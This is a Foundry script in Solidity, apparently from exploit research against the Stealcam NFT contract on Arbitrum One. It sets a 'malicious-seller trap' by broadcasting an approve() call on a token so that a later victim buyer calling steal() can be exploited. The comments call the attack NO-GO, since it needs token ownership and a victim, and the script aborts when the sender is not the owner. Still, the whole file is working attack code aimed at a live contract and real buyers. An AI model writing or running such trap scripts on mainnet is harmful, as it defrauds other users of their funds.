// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IStealcam {
    function owner() external view returns (address);
    function ownerOf(uint256 id) external view returns (address);
    function getApproved(uint256 id) external view returns (address);
    function previousStealPrice(uint256 id) external view returns (uint256);
    function approve(address spender, uint256 id) external;
}

/// @notice EX-328 Stealcam malicious-seller trap step (NO-GO: requires victim buyer).
/// @dev This script ONLY performs the seller-side `approve(alt, tokenId)` transaction.
///      It never calls steal() and never moves ETH. In dry-run mode it aborts cleanly when the
///      sender is not the current token owner. Broadcast requires CONFIRM_BROADCAST in submit.sh.
contract StealcamTrap is Script {
    address constant STEALCAM = 0x2F60c9Cee6450a8090E17a79E3dd2615a1c419EB;
    uint256 constant DEFAULT_TOKEN_ID = 19280;

    function run() external {
        require(block.chainid == 42161, "WRONG CHAIN: expected Arbitrum One chain id 42161");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        uint256 tokenId = vm.envOr("TOKEN_ID", DEFAULT_TOKEN_ID);
        address alt = vm.envOr("ALT_ADDRESS", sender);
        bool dryRunOnly = vm.envOr("DRY_RUN_ONLY", false);

        IStealcam s = IStealcam(STEALCAM);
        address currentOwner = s.ownerOf(tokenId);
        uint256 prevPrice = s.previousStealPrice(tokenId);
        uint256 minSteal = (prevPrice * 110) / 100 + 0.001 ether;
        address existingApproval = s.getApproved(tokenId);

        console2.log("chain_id:", block.chainid);
        console2.log("stealcam:", STEALCAM);
        console2.log("sender:", sender);
        console2.log("tokenId:", tokenId);
        console2.log("currentOwner:", currentOwner);
        console2.log("existingApproval:", existingApproval);
        console2.log("previousStealPriceWei:", prevPrice);
        console2.log("nextMinStealWei:", minSteal);
        console2.log("altAddress:", alt);

        if (currentOwner != sender) {
            console2.log("PREFLIGHT_ABORT: sender is NOT the current token owner.");
            console2.log("EX-328 verdict NO-GO: attacker cannot set the trap without owning the token;");
            console2.log("and even an owner needs a victim buyer calling steal() in a later tx.");
            console2.log("No transaction broadcast.");
            if (dryRunOnly) return;
            revert("NOT_TOKEN_OWNER: acquire token first; victim buyer gate remains");
        }
        require(alt != address(0), "ALT_ADDRESS zero");
        require(existingApproval == address(0) || existingApproval == alt, "unexpected existing approval");

        vm.startBroadcast(pk);
        s.approve(alt, tokenId);
        vm.stopBroadcast();

        require(s.getApproved(tokenId) == alt, "approve failed");
        console2.log("seller trap approval set; waiting for victim steal() (not broadcastable without buyer).");
    }
}
